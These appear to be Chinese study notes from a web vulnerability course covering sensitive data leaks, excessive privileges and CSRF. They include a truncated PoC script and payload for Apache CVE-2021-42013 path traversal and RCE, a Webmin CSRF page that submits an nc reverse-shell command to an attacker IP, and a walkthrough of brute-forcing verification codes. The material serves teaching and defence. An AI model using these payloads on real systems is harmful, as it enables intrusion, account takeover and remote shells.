**定义**：如果应用系统向一个**未得到访问授权的用户**暴露了敏感信息，那么这就是一种敏感数据泄露风险。

**严重级别取决于三个变量**：① 应用系统执行的上下文；② 被泄露敏感数据的类型；③ 攻击者从中获取的收益。

###### 敏感数据的分类（p23）

| 分类 | 具体内容 |
|---|---|
| **个人信息** | 即时通讯消息、银行卡信息、交易信息、健康信息、地理位置信息、订单信息 |
| **系统状态信息** | 操作系统信息、环境变量信息、第三方包信息 |
| **网络及配置信息** | — |
| **应用系统代码及内部状态信息** | — |
| **元数据信息** | — |

###### 数据敏感性因群体而异（p23）

不同群体对数据保护有不同诉求，原文列举：
- 应用系统开发者；
- 应用系统引入的第三方数据的**原始拥有者**；
- 应用系统管理员（**业务层、应用层、系统层、运维层**四个层次）；
- 应用系统的直接用户。

###### 数据泄露方式的多样性（p23）

1. **代码层直接插入**：直接将敏感数据插入到某个消息或资源中，该消息/资源被未授权用户访问 → 泄露；
2. **系统内部错误导致**：由于系统内部错误直接将敏感数据插入到资源文件中，例如 **Web 脚本错误泄露应用系统的全路径**；
3. **编码问题导致**：代码层对敏感数据管理良好，但由于编码问题导致敏感数据资源被意外展示。

> [!note] 关键结论
> **敏感数据泄露并非单一的技术问题**，它不仅具备多种风险形态，有时候更是**设计层面考虑不全面**导致的。这正是它难以被扫描器发现、并长期位居风险榜前列的原因。

#### 四类典型风险场景（p23-p26）

###### 场景 1：应用系统逻辑设计问题（p24）

**问题代码（Perl）**——对不同的"用户名错/密码错"给出**不同**的反馈：

```perl
my $username = param('username');
my $password = param('password');
if ( IsValidUsername($username) )
{
   if ( IsValidPassword($username, $password) )
   {
       print "Login successful";
   }
   else
   {
       print "Login failed - incorrect password";
   }
}
else
{
   print "Login failed - incorrect username";
}
```

**推荐实现**——统一错误输出：

```perl
print "Login failed - incorrect username or password"
```

| 对比 | 差异化报错 | 统一报错 |
|---|---|---|
| 用户名错误 | `Login failed - incorrect username` | `Login failed - incorrect username or password` |
| 密码错误 | `Login failed - incorrect password` | `Login failed - incorrect username or password` |
| 攻击者收益 | 可**遍历合法用户名**，再暴力破解或社工库撞库 | 无法区分两种失败 |
| 用户友好性 | 略高 | 未丧失（原文明确说明"在没有丧失用户友好性的同时强化了安全性"） |

> [!warning] 高频易错点：用户名枚举（Username Enumeration）
> "用户名不存在"/"密码错误"的差异化提示，等价于**给攻击者提供了一个免费的"用户名有效性 Oracle"**。
> 同理适用于：注册页的"该手机号已注册"、找回密码页的"用户不存在"、登录接口的**响应时间差异**。

###### 场景 2：异常处理问题（p24-p25）

```php
try {
   openDBConnection();
} catch (Exception $e) {
   echo 'Caught exception:', $e->getMessage();
}
```

**后果**：如果由于网络原因（原文标注"常见"）或其他原因导致 Exception，会在用户页面出现 Exception 信息，其中就可能包含**数据库连接的相关信息**。

> [!warning] 修复方向
> 异常信息**记录到日志**（服务端可审计），但**回显给用户统一文案**。这条与第 26 讲"包含敏感信息的报错"是同一主题的两面——本讲侧重"泄露"，第 26 讲侧重"如何把安全开发标准落进项目"。

###### 场景 3：应用部署问题（p25）

```jsp
<% if (Boolean.getBoolean("debugEnabled")) { %>
   User account number: <% =account_num %>
<% } %>
```

**后果**：部署应用过程中若未将 `debugEnabled` 设置为 `False`，敏感的调试信息会被输出到用户可访问的页面。

> [!warning] 反直觉结论
> 调试开关是**部署配置项**，不是代码缺陷——代码写得再对，上线漏配就出事。这类问题属于 **A05 Security Misconfiguration**（第 28 讲会系统展开）。

###### 场景 4：权限获取问题（p25-p26）

```xml
<uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
```

```java
locationClient = new LocationClient(this, this, this);
locationClient.connect();
Location userCurLocation;
userCurLocation = locationClient.getLastLocation();
...
```

**问题**：为满足地理位置获取需求，`ACCESS_FINE_LOCATION` 权限**有些过高**了；有时候只需要 `ACCESS_COARSE_LOCATION` 即可满足需求。

> [!note] 关键结论（原文 p26）
> "很多应用对于权限的滥用远不止于权限颗粒度，随着法律法规的健全，应用开发过程中我们对于权限的申请和使用需要越来越谨慎。"
> → 权限申请要遵循**最小必要**，并随合规要求（如个人信息保护法）收紧。

#### 案例实战：2021 年某攻防演练行动中的某集团 ERP 系统（p26-p28）

> [!info] 案例性质
> 该漏洞是一个**由程序设计逻辑问题引发的敏感数据泄露漏洞**，同时包含"业务敏感数据泄露"与"程序逻辑设计不当"两种安全风险。

**攻击链路（5 步）**：

| 步 | 动作 | 关键观察 |
|---|---|---|
| 1 | 通过官网链接或 URL 地址**爆破**，找到"密码找回"功能界面 | 该功能支持通过**手机验证码**更新密码 |
| 2 | 尝试不同输入，探测返回结果差异 | 返回的**报错信息足够清晰**，能帮助判断每次输入的正确性 → 符合本讲"场景 1" |
| 3 | 寻找真实存在的用户名 + 手机号 | 途径 A：社会工程学；途径 B：**查找公开资源**（本次采用） |
| 4 | 通过公开资源定位真实账号 | 找到一份该系统的**使用说明视频**：登录过程密码以星号显示，但**用户名可确定**；登录后的账号信息配置界面**包含手机号** |
| 5 | 填正确用户名和手机号 → 获取验证码 → 猜测验证码 | 使用 **Burp 拦截请求 + 请求重放**，将验证码部分设为 payload 爆破 |

**第 3 步的信息来源（值得记住的技巧）**：厂商公开的**产品演示视频/使用说明书**往往会泄露真实账号、手机号、内部路径等。

**验证码爆破（原文细节）**：

- 一般应用系统设计中验证码范围主要有两种：
  - `0000-9999`（4 位）
  - `000000-999999`（6 位）
- 工具用法：**Burp 请求重放（Repeater）/ Intruder**，payload 设置为验证码字段，范围 `0000-9999`
- 第一轮结果：**所有请求结果长度都一致** → 未找到正确验证码
- 两种可能性：① 验证码是 6 位而非 4 位；② 验证码已过期
- 第二轮：payload 范围改为 `000000-999999` 重新启动重放攻击
- **约 3 个小时后**成功爆破出正确验证码，访问控制绕过部分宣告成功

> [!warning] 关键安全误区：验证码有效期不是"绝对防线"
> 原文明确指出：一般验证码的有效期大概在 **10～30 分钟**，本次攻击的系统**并不具备该限制**（既无有效期限制，也无尝试次数限制）。
> 但作者进一步说明：**即使目标系统存在有效期限制，仍然可以通过多线程并发爆破的方式在有限时间内碰撞出正确验证码**。
> → 结论：**验证码必须有"错误次数限制 + 锁定/熔断"**，光靠有效期不够；4 位数字验证码（10⁴ = 10000 种）在无频控时等于不设防。

> [!note] 关键结论：从黑盒到白盒的信号（原文 p26）
> "在尝试漏洞挖掘过程中，如果能够根据**返回结果的差异性**来判断函数内部的执行逻辑，对攻击者而言是非常有利的信号，因为这意味着**黑盒的动态测试转变为白盒测试，大幅降低了攻击难度**。"
> → 这一条是本讲最通用的方法论：**寻找 Oracle（差异性回显）** 是逻辑漏洞挖掘的第一生产力。

#### 检测及防御方案（p29）

**为什么传统工具不灵**：数据泄露风险的来源主要是**逻辑层面、设计层面或权限层面**的问题，导致传统的防御方案和扫描器很难发挥作用。

| 阶段 | 方案 | 作用 |
|---|---|---|
| **开发及设计阶段** | 引入**威胁建模**（Threat Modeling）及审计工具 | 通过对系统功能以及业务流程的威胁建模，协助发现逻辑层面及设计层面引入的安全风险，消除许多常见安全隐患 |
| **开发中 / 线上运营中** | **BAS**（Breach & Attack Simulation Platform，自动化模拟攻击） | 动态安全分析：更全面地覆盖系统功能及接口，发现**深层次安全问题** |
| **开发中 / 线上运营中** | **SAST**（Static Application Security Testing） | 静态安全分析：从**代码脆弱性角度**发现并消除安全隐患 |

> [!note] 三类工具的分工（记忆锚点）
> - **威胁建模** → 在设计图纸阶段发现"这个流程本身就错了"；
> - **SAST** → 看代码，找"脆弱写法"（如异常直接 echo）；
> - **BAS/DAST** → 跑起来打，找"运行时暴露面"（如差异化报错、验证码可爆破）。
> 三者互补，不能互相替代。

#### 总结（p29-p30）

**敏感数据泄露的两种危害分类**：

| 类型 | 危害 | 特点 |
|---|---|---|
| **业务敏感数据泄露** | 危害性巨大，直接影响公司品牌和业务运行 | 直接后果型 |
| **技术敏感信息泄露** | 往往不能对应用系统安全性产生**直接**威胁 | 但配合其他漏洞综合利用可实现 **1+1>2** 的效果——其他漏洞利用过程所需的重要信息也许就隐藏在泄露的技术敏感信息中 |

**四种非技术性敏感数据泄露场景回顾**：① 应用系统设计阶段逻辑问题；② 异常处理输出不当；③ 应用部署时未关闭调试开关；④ 权限获取过多。

> [!question] 思考题（原文）
> 通过本节课的探讨，你可以在实际场景中找到一个典型的潜在敏感数据泄露风险点吗？

> [!note] 留言补充：日志是最常见的泄露源（p31）
> 读者"这是白猫"："感觉最多的泄露还是打日志造成的，尤其是前台日志。为了调试方便把日志直接打印在前台，发布时也没有删除。"
> **作者回复**："很多泄露问题其实是上线之前没有经过安全审计造成的，开发过程为了方便总是有很多小魔法操作。"
> → 上线前的**安全审计 checklist** 应显式包含"前台日志/调试输出是否已关闭"。

---

### 04 权限不合理：攻击者进来就是 root 权限？（p32）

> [!tip] 本讲定位
> 开篇用"关掉杀毒软件装破解软件 → 3 天后电脑中毒开不了机"的故事说明：**为了临时性操作破坏权限边界**是最常见的权限事故来源。
> 本讲的核心是 **最小权限原则（Principle of Least Privilege）** 在运行时的两面：**高权限运行** 与 **降权失败**。

#### 什么是权限不合理（p33）

| 概念 | 定义 |
|---|---|
| **权限** | **终端角色的一种属性**（用户就是一种终端角色） |
| **权限管理** | 与权限相关的**赋予、处理、管理**过程的统一实现——赋予终端执行某种特殊操作的权利 |
| **举例** | 运维人员在运维场景下获得系统维护权限，如重启服务器（原文强调"服务器重启可不是常规操作权限"） |
| **权限不合理** | 不合理的权限赋予、权限处理以及权限管理过程 |

**权限问题的两种时间形态**（原文 p32）：
- **临时性**：为了某些临时性的操作破坏权限边界（如关杀软）；
- **长期性**：配置原因或代码原因导致的长期权限过高。

#### 为什么运行时权限过高危险（p33）

权限升高会引发**两级放大效应**：

1. 随着应用软件执行权限提高（如运行在 `root` 或 `Administrator`），**操作系统或软件环境提供的安全检查可能会失效**；
2. 由于操作环境权限提升，**已经存在的中低危安全风险可能因此升级为高危安全漏洞**。

> [!warning] 关键结论：权限决定了漏洞的"最终伤害值"
> 同样一个任意文件读漏洞，跑在 `www-data` 上只能读 Web 目录，跑在 `root` 上能读 `/etc/shadow`；一个注入漏洞，数据库跑在 DBA 权限上就能直接 RCE。
> **权限配置本身就是漏洞评级函数的输入参数。**

#### 两类典型攻击场景（p33-p34）

###### 场景 1：高权限运行应用（p33）

**原理**：安装和运行组件的过程中，某些程序组件的运行环境设置的权限过高，导致**低权限应用通过服务调用关系**可以完成提权操作。

> [!note] 归属判断
> 原文明确指出：**与开发层面相比，这一类问题的发生更多倾向于运维层面**。
> 典型场景：攻击者通过 WebApp 挖掘出注入类型漏洞，而数据库运行在 `root` 或 `Administrator` 权限，则可以通过**注入提权**的方式尝试远程命令执行。

###### 场景 2：降权时出现异常（p33-p34）

```python
def makeNewUserDir(username):
   ...
   try:
       raisePrivileges()
       os.mkdir('/home/' + username)
       lowerPrivileges()
   except OSError:
       return False
   ...
```

**问题链条**：
1. 代码包含一次**短暂提权**，`raisePrivileges()` → 目标操作 → `lowerPrivileges()`；
2. `username` 是**外部输入参数**，可能因输入不合法、安全过滤不严格等原因导致 `mkdir` 报错并抛出异常；
3. 一旦触发异常，**`lowerPrivileges()` 就无法得到执行**；
4. 程序将持续以**高权限状态运行**，为后续漏洞利用提供舒适环境。

> [!warning] 高频易错点：异常路径上的权限泄漏
> 这是本讲最值得记住的一条：**降权必须放在 `finally` 里，或至少在异常处理分支里再调用一次降权**。
> 原文的修复建议也是这个方向——"当进行降权时，不要忘记**额外调用检测函数以确保权限被成功降低**，防止出现降权函数执行失败导致权限没有降低的情况"。

#### 案例实战：CVE-2021-42013（p34-p39）

###### 漏洞简介（p34）

| 属性 | 值 |
|---|---|
| CVE | `CVE-2021-42013` |
| 软件 | **Apache HTTP Server** |
| 等级 | 高危 |
| 后果 | 服务器**路径遍历**、**关键文件泄露**以及**远程命令执行（RCE）** |
| 性质 | 原文结论：一个**由于配置不当**引发的权限相关漏洞 |

**版本时间线（重要考点）**：

| 版本 | 发布日期 | 说明 |
|---|---|---|
| 2.4.49 | 2021-09-15 | 存在 `CVE-2021-41773` |
| 2.4.50 | 2021-10-04 | 修复 `CVE-2021-41773`，但**修复不完善** |
| 2.4.51 | （修复后发布） | 修复 `CVE-2021-42013` |

> [!note] 关键结论
> `CVE-2021-42013` 是 `CVE-2021-41773` 的"兄弟漏洞"——安全研究人员在 2.4.50 发布的**次日**就发现了修复不完善导致的变种。
> **教训：安全补丁必须做"绕过回归测试"，不能只验证原始 PoC 是否失效。**

###### 方案一：源码编译安装 httpd 2.4.50（p34-p35）

源码下载地址：`https://archive.apache.org/dist/httpd/httpd-2.4.50.tar.gz`（历史源码可在 apache 官网 `Index of /dist/httpd` 找到）。

**环境依赖（Ubuntu Server，Docker 或虚拟机均可）**：

```bash
apt install libapr1 libapr1-dev
apt install libaprutil1 libaprutil1-dev
apt install libpcre3 libpcre3-dev
```

**编译安装**：

```bash
# Extract
tar -xvf httpd-2.4.50.tar.gz
cd httpd-2.4.50
# Configure
./configure
# Compile
make
# Install
make install
# Test
/usr/local/apache/bin/apachectl -k start
```

**必须修改的配置（原文强调：完全默认配置下该漏洞不存在）**：

```apache
# 1.
<Directory />
   Require all granted
</Directory>
# 2.
LoadModule cgid_module modules/mod_cgid.so
```

两处修改的含义：① **许可 Apache 服务器对文件系统的访问操作**；② **加载 `mod_cgid` Module**（这是 RCE 的必要条件——CGI 模块被启用）。

> [!warning] 为什么这个漏洞影响面大
> 原文明确指出：**"在部署 WebApp 的过程中这两处修改是非常普遍的，因此该漏洞的影响范围非常大。"**

**服务状态确认**：

```bash
root@1dd54d1b3962:/home# netstat -antp
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State      
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN     
```

###### 方案二：MiTuan 靶场（p36）

访问 MiTuan，搜索 **[极客时间 - 漏洞挖掘与智能攻防实战]** 并选择 **[CVE-2021-42013]** 即可测试。

**PoC 脚本（原文原样保留，注意脚本名为 `PoC.sh`，而执行时用的是 `CVE-2021-42013.sh`）**：

```bash
#!/bin/bash
if [[ $1 == '' ]]; [[ $2 == '' ]]; then
 echo Set [TAGET-LIST.TXT] [PATH] [COMMAND]
 echo ./PoC.sh targets.txt /etc/passwd
 echo ./PoC.sh targets.txt /bin/sh id
 exit
fi
for host in $(cat $1);
do
 echo $host
 if [[ $3 == '' ]]; then
   curl -v --path-as-is "$host/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32
   exit
 fi
 curl -s --path-as-is -d "echo Content-Type: text/plain; echo; $3" "$host/cgi-
done
```

> [!warning] 原文缺失（如实标注）
> 上面两条 `curl` 命令在原文中**被截断**，末尾不完整（`%%32` 与 `$host/cgi-` 后均无后续）。
> 从上下文可判断：第一条是**读文件**（访问 `/icons/` 后用双重编码的 `../` 逃逸），第二条是**命令执行**（POST 到 `cgi-bin/` 下的脚本）。**原文此处内容缺失，不做补全推测。**

**执行结果（任意文件读）**：

```bash
root@1dd54d1b3962:/home# ./CVE-2021-42013.sh targets.txt /etc/passwd
127.0.0.1
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
```

**执行结果（远程命令执行）**：

```bash
root@1dd54d1b3962:/home# ./CVE-2021-42013.sh targets.txt /bin/sh id
http://127.0.0.1
uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

> [!note] 关键结论（呼应本讲主题"权限"）
> RCE 拿到的 uid 是 `1(daemon)`，**不是 root**——这正是"权限决定伤害值"的正面示例：Apache 的 worker 进程以 `daemon` 运行，所以即便被 RCE，攻击者仍需二次提权。

###### CVE-2021-41773 源码分析（p37-p39）

**核心位置**：源码文件 `/home/httpd-2.4.49/server/util.c`，核心函数 **`ap_normalize_path(char *path, unsigned int flags)`**。

**关键代码段 part1（百分号解码）**：

```c
    while (path[l] != '\0') {
        /* RFC-3986 section 2.3:
         *  For consistency, percent-encoded octets in the ranges of
         *  ALPHA (%41-%5A and %61-%7A), DIGIT (%30-%39), hyphen (%2D),
         *  period (%2E), underscore (%5F), or tilde (%7E) should [...]
         *  be decoded to their corresponding unreserved characters by
         *  URI normalizers.
         */
        // 老师添加的注释 - part1
        if ((flags & AP_NORMALIZE_DECODE_UNRESERVED)
                && path[l] == '%' && apr_isxdigit(path[l + 1])
                                  && apr_isxdigit(path[l + 2])) {
            const char c = x2c(&path[l + 1]);
            if (apr_isalnum(c) || (c && strchr("-._~", c))) {
                /* Replace last char and fall through as the current
                 * read position */
                l += 2;
                path[l] = c;
            }
        }
```

**part1 的效果**：检测到路径中存在 `%` 字符时，如果紧跟的 2 个字符是十六进制字符，就会进行 URL 解码，转换成标准字符。**效果：`%2e` -> `.`**

**关键代码段 part2（路径段收缩）**：

```c
        if (w == 0 || IS_SLASH(path[w - 1])) {
            /* Collapse ///// sequences to / */
            if ((flags & AP_NORMALIZE_MERGE_SLASHES) && IS_SLASH(path[l])) {
                do {
                    l++;
                } while (IS_SLASH(path[l]));
                continue;
            }

            // 老师添加的注释 - part2
            if (path[l] == '.') {
                /* Remove /./ segments */
                if (IS_SLASH_OR_NUL(path[l + 1])) {
                    l++;
                    if (path[l]) {
                        l++;
                    }
                    continue;
                }
                /* Remove /xx/../ segments */
                if (path[l + 1] == '.' && IS_SLASH_OR_NUL(path[l + 2])) {
                    /* Wind w back to remove the previous segment */
                    if (w > 1) {
                        do {
                            w--;
                        } while (w && !IS_SLASH(path[w - 1]));
                    }
```

**part2 的效果（漏洞成因）**：
- 判断是否存在 `../`：如果路径中存在 `%2e./` 形式，**就会检测到**；
- 但是出现 **`.%2e/`** 这种形式时，**就不会检测到**；
- 效果：**使用 `.%2e/` 或者 `%2e %2e` 绕过对路径穿越符的检测**。

**由此构建的 PoC（原样保留）**：

```text
$host/cgi-bin/.%2e/%2e%e/%2e%e/%2e%e/%2e%e/%2e%e/%2e%e/%2e%e/%2e%e/%2e
```

> [!warning] 原文笔误（显式标注）
> 上述 PoC 在原文中写作 `$host/cgi-bin/.%2e/%2e%e/...`——按 part2 的分析逻辑，正确的穿越序列应为 `.%2e/` 重复（即 `.%2e/.%2e/...`）；原文大量写成了 `%2e%e`（少一个 `2`）。
> **原文此处存在明显的排版/笔误**，原理描述（`.%2e/`）与 PoC 字面（`%2e%e/`）不一致，以原理描述为准。

> [!info] 建议复习原书图表：第 37-39 页 - ap_normalize_path 核心代码注释图
> 一句话概括：该图把 `ap_normalize_path` 拆成"先百分号解码（`%2e`→`.`）→ 再判断并收缩 `../` 段"两拍；
> 核心结论是**解码与检测的顺序错位**：解码发生在检测之前，且被解码出来的 `.` 不会再触发第二次 `../` 判定，于是 `.%2e/` 这种"半编码"形态可以穿过检测。

> [!note] 方法论：修复方向（从源码层面理解）
> 正确的修复是**先规范化（normalize）再校验，或把"'%' 及其后续"整体作为穿越序列的一部分来识别**；而不是"先解一段、再查一段"。这条与第 02 讲的"字符串层 vs 规范路径层"是同一个根因的两种表现。

#### 防御及检测（p39）

| 阶段 | 措施 |
|---|---|
| **架构设计阶段** | 1. 使用**最小权限原则**运行代码；如果可能，为任务代码创建一个**独立的、拥有受限权限的账户**（举例：**数据库应用很少以 DBA 的形式长时间运行**）<br>2. 识别出**需要额外权限的函数**并做好"**权限隔离**"：通过封装把高权限需求函数与其他代码分割开，同时 **尽量晚地提权、尽量早地降权**，防止外部输入干扰高权限代码段 |
| **开发实现阶段** | 1. 对高权限代码段给予足够关注，在**输入检测层面**提供更严格的审核以及限制策略<br>2. 降权时**不要忘记额外调用检测函数**以确保权限被成功降低，防止降权函数执行失败 |
| **系统配置阶段** | 对于复杂应用系统，确保**配置文件得到良好的审计**——配置文件往往会大幅度影响应用系统的权限级别 |

#### 总结与思考题（p39-p40）

**本讲回顾**：权限相关漏洞有时与**运维**相关（高权限运行应用），有时与**开发**相关（开发时降权失败）；本讲对两种情况分别列举了典型攻击场景。

**安全建设三条**：① 通过函数封装、用户隔离等方式最小权限运行代码；② 对高权限代码给予额外的输入检测以及函数检查；③ 对复杂应用系统的配置文件进行安全审计。

> [!question] 思考题（原文）
> 这节课我们研究了 CVE-2021-41773 漏洞，你可以继续完成 **CVE-2021-42013** 漏洞的分析吗？

> [!note] 原文定位说明
> 正文既分析了 CVE-2021-42013 的复现，也分析了 CVE-2021-41773 的源码成因（称之为 42013 的"前一版本"）。思考题要求读者自行完成 42013 的分析——**两讲的编号关系在本文中按"41773（2.4.49）→ 42013（2.4.50，修复不完善）"理解。**

---

### 05 CSRF：为什么用户的操作他自己不承认？（p41）

> [!tip] 本讲定位
> 开场故事：男二号趁你上厕所，用你的手机给小美发微信"小美，你闺蜜真好看，可以介绍给我吗？"——**男二完成了"借你的手发消息"**。
> 复习要点：CSRF 是**细分漏洞类型**而非漏洞类别（作者原话），但影响力足够大，值得单独一讲。本讲的精华是**四种防御方案的对比与各自的失效条件**。

#### 什么是 CSRF（p42）

- 全名：**Cross-Site Request Forgery**，中文名**跨站点请求伪造**
- 定义：让 Web 应用程序**不能有效地分辨一个外部的请求是否真正来自发起请求的用户**——虽然这个请求可能**构造完整、输入合法**
- 成因：Web 应用在设计过程中**没有充分考虑来自客户端请求的验证机制**
- 攻击者视角：通过一个 **URL、图片加载或者 XMLHttpRequest** 等方式，让用户触发一个自动化请求发送行为，该请求在 Web Server 接受时**会被认为是合法的**

> [!note] 关键结论：CSRF 的两条隐含前提
> 1. 请求本身是**"合法"的**——参数完整、格式正确（所以输入校验拦不住它）；
> 2. 请求携带了**用户的凭证**（Cookie/Session 自动带上）——服务端只能认凭证，无法认"意图"。
> 因此 CSRF 防的不是"请求内容"，而是"**请求来源与意图**"。

#### 典型攻击场景（p42-p43）

**受害站点页面（HTML 表单）**：

```html
<form action = "/url/profile.php" method = "post">
   <input type = "text" name = "firstname" />
   <input type = "text" name = "lastname" />
   <br/>
   <input type = "text" name = "email" />
   <input type = "submit" name = "submit" value = "Update" />
</form>
```

**服务端 `profile.php`（PHP）**：

```php
// initial the seesion in order to validate sessions
session_start();
// if the session is registered a valid user the allow update
if ( !session_is_registered("username") )
{
   echo "invalid session detected!";
   // Redirect user to login page
   ...
   exit;
}
// The user session is valid, so process the request
// and update the information
update_profile();
```

> [!warning] 易错点：这段代码"有防护"但仍挡不住 CSRF
> 原文明确指出：这段代码**包含了用户身份的有效性认证，阻止了越权访问**（对应第 01 讲的访问控制）。
> 但它**不能有效防止 CSRF**——因为 CSRF 攻击中，用户是**已登录的合法用户**，Session 校验全部通过。
> → **认证（Authentication）≠ 意图确认（Intent Verification）**。

**攻击页面（托管在攻击者站点）**：

```html
<script>
   function attack()
   {
       form.email = "attacker@example.com"
       form.submit();
   }
<script>
<body onload = "attack()">
   // ...
</body>
```

**攻击效果**：当攻击代码在浏览器中加载时触发 `attack()` 函数；若用户此时保持受害站点的登录状态，受害站点会收到来自该用户的请求，内容为**将 E-mail 更新为攻击者的邮件地址**。
后续攻击操作（如**邮件验证码**）都会发送到攻击者邮箱。

> [!warning] 原文笔误
> 上述攻击代码中 `form.email` 与 `form.submit()` 未指明具体 form 对象，且末尾 `<script>` 应为 `</script>`（缺少闭合斜杠）。**原文此处代码不完整**，原理不受影响。

> [!info] 代码年代提示（笔记补充，非原文）
> `session_is_registered()` 是 PHP 4 时代的 API，在 **PHP 5.4.0 已被移除**。原文代码为教学示例，实际项目中不应使用。

#### CSRF 攻击的三大特征（p43，高频考点）

| # | 特征 | 说明 |
|---|---|---|
| 1 | **一般发生在跨域场景下** | 主要原因是外域相较于被攻击目标通常**安全级别更低，攻击者更容易控制** |
| 2 | **没有获取到用户的登录凭据** | 只是**借用户之手**发送了恶意的请求 |
| 3 | **攻击方式多样** | 图片 URL、超链接、表单提交等许多方式 |

#### 案例实战：CVE-2021-31760（p43-p48）

###### 漏洞简介（p44）

| 属性 | 值 |
|---|---|
| CVE | `CVE-2021-31760` |
| 软件 | **Webmin** —— 基于 Web 的系统配置工具，开源，主要由 **杰米·卡梅隆（Jamie Cameron）** 和 Webmin 社区共同维护 |
| 功能 | 允许用户配置操作系统内部信息（用户、磁盘配额、服务、配置文件），以及修改控制开源应用（Apache、MySQL 等） |
| 影响版本 | **Webmin 1.973** |
| 效果 | 通过 CSRF 漏洞利用实现 **远程命令执行（RCE）** |
| 靶场 | MiTuan 搜索 `CVE-2021-31760` |

###### 漏洞挖掘过程（p44-p45）

从官方 GitHub 仓库下载 1.973 版本源码（`GitHub - webmin/webmin: Powerful and flexible web-based server management control panel`），进入 `proc` 目录打开 `run.cgi`：

```bash
hunter@HunterdeiMac  ~/Downloads/webmin/proc  vim run.cgi
```

`run.cgi` 节选（原文）：

```perl
...
$in{'input'} =~ s/\r//g;
$cmd = $in{'cmd'};
if (&supports_users()) {
   defined(getpwnam($in{'user'})) || &error($text{'run_euser'});
   &can_edit_process($in{'user'}) || &error($text{'run_euser2'});
   if ($in{'user'} ne getpwuid($<)) {
       $cmd = &command_as_user($in{'user'}, 0, $cmd);
       }
   }
if ($in{'mode'}) {
   # fork and run..
   if (!($pid = fork())) {
       close(STDIN); close(STDOUT); close(STDERR);
       &open_execute_command(PROC, "($cmd)", 0);
       print PROC $in{'input'};
       close(PROC);
       exit;
       }
   &redirect("index_tree.cgi");
   }
else {
   # run and display output..
   &ui_print_unbuffered_header(undef, $text{'run_title'}, "");
   print "<p>\n";
   print &text('run_output', "<tt>".&html_escape($in{'cmd'})."</tt>"),"<p>\n";
   print "<pre>";
   $got = &safe_process_exec_logged($cmd, 0, 0,
                    STDOUT, $in{'input'}, 1);
   if (!$got) { print "<i>$text{'run_none'}</i>\n"; }
   print "</pre>\n";
   &ui_print_footer("", $text{'index'});
   }
&webmin_log("run", undef, undef, \%in);
```

**分析结论**：程序代码主体**并没有关于访问来源的审计**（无 CSRF 防护）；且漏洞触发点是 `run.cgi`，因此**可直接通过 CSRF 构建 RCE**——原文称之为"非常理想的漏洞利用场景"。

###### PoC 构造（p45-p46）

```html
<html>
       <head>
           <meta name="referrer" content="never">
       </head>
 <body>
   <form action="http://your_mituan_app_address/proc/run.cgi" method="POST">
     <input type="hidden" name="cmd" value="mkfifo /tmp/378; nc your_ip your_p
     <input type="hidden" name="mode" value="0" />
     <input type="hidden" name="user" value="root" />
     <input type="hidden" name="input" value="" />
     <input type="hidden" name="undefined" value="" />
     <input type="submit" value="Submit request" />
   </form>
   <script>
     document.forms[0].submit();
   </script>
 </body>
</html>
```

**PoC 三要素**：
1. `<meta name="referrer" content="never">` —— **去掉 Referer**，规避来源检查；
2. `document.forms[0].submit()` —— 页面加载即自动提交；
3. `cmd` 字段为反弹 shell 命令（原文此处 `value="mkfifo /tmp/378; nc your_ip your_p` **被截断**，完整意图见下方三步说明）。

**`cmd` 命令的三段作用（原文 p46）**：

1. **创建一个命名管道 378**（`mkfifo /tmp/378`）；
2. **Webmin 作为客户端使用 nc 连接黑客控制的服务端**，接收命令，并通过**匿名管道**将命令重定向到 bash；
3. **bash 执行服务端发来的命令**，将输出重定向到命名管道 378，并通过命名管道 378 将输出重定向回 nc 发送给服务端。

> [!note] 技术要点
> 一次攻击里同时用了**一条匿名管道 + 一条命名管道**，"各司其职"：匿名管道承载"命令流"，命名管道承载"结果流"，从而绕开 nc 单通道无法同时收发的问题。这是反弹 shell 的经典构造。

**利用流程**：① 以管理员身份登录 Webmin；② 在自己的服务器上启动监听 `nc -l -p 1337`；③ 用浏览器直接打开构造好的 HTML 页面 → nc 已接入 Webmin 服务器的 bash，可执行任意命令。

###### 漏洞分析：为什么 Webmin 有防护还是中招（p46-p48）

**关键配置项**：

```text
/etc/webmin/config -> referers_none=0
```

**修复方式**：

```bash
// 将referers_none=0修改为referers_none=1
vim /etc/webmin/config
// 重启webmin服务
service webmin restart
```

**调用链追踪（原文给出的三层调用关系）**：

```perl
# run.cgi
# line 5
require './proc-lib.pl';
&ReadParse();
$access{'run'} || &error($text{'run_ecannot'});
...
# proc-lib.pl
# line 9
&init_config();
...
# web-lib-funcs.pl
# line 5142
   if (!$gconfig{'referers_none'}) {
       # Known referers are allowed
       $trust = 1;
       }
   elsif ($trustvar == 2) {
       # Module wants to trust unknown referers
       $trust = 1;
       }
   else {
       $trust = 0;
       }
   }
...
# webmin/web-lib-funcs.pl
# line 5205
# function init_config
...
if (!$trust) {
   # Looks like a link from elsewhere .. show an error
   $current_theme = undef;
   &header($text{'referer_title'}, "", undef, 0, 1, 1);
   $prot = lc($ENV{'HTTPS'}) eq 'on' ? "https" : "http";
   my $url = "<tt>".&html_escape("$prot://$ENV{'HTTP_HOST'}$ENV{'REQUEST_URI'}
   if ($referer_site) {
       # From a known host
       print &text('referer_warn',
               "<tt>".&html_escape($r)."</tt>", $url);
       print "<p>\n";
       print &text('referer_fix1', &html_escape($http_host)),"<p>\n";
       print &text('referer_fix2', &html_escape($http_host)),"<p>\n";
       }
   else {
       # No referer info given
       print &text('referer_warn_unknown', $url),"<p>\n";
       print &text('referer_fix3u'),"<p>\n";
       print &text('referer_fix2u'),"<p>\n";
       }
   print "<p>\n";
   &footer();
   exit;
   }
...
```

**结论**：`referers_none` 配置项的启用/关闭，可以影响 `run.cgi` 的工作流程，使其对**包含不同 referers 的 http request** 继续提供支持。

> [!warning] 反直觉结论 1：配置项默认不安全 = 漏洞真实存在
> 作者的惊讶点在于："**也许正是这个原因，截至写稿时，Webmin 已经在存在漏洞的版本发布了至少 5 次更新，但是却并没有修复该漏洞。**"
> → 因为官方认为这是**配置问题**而非代码问题，默认配置（`referers_none=0`）下才会被利用。这提示我们：**安全能力的"默认开启"本身是安全设计的一部分**。

> [!warning] 反直觉结论 2：Referer 检查挡不住同域 CSRF
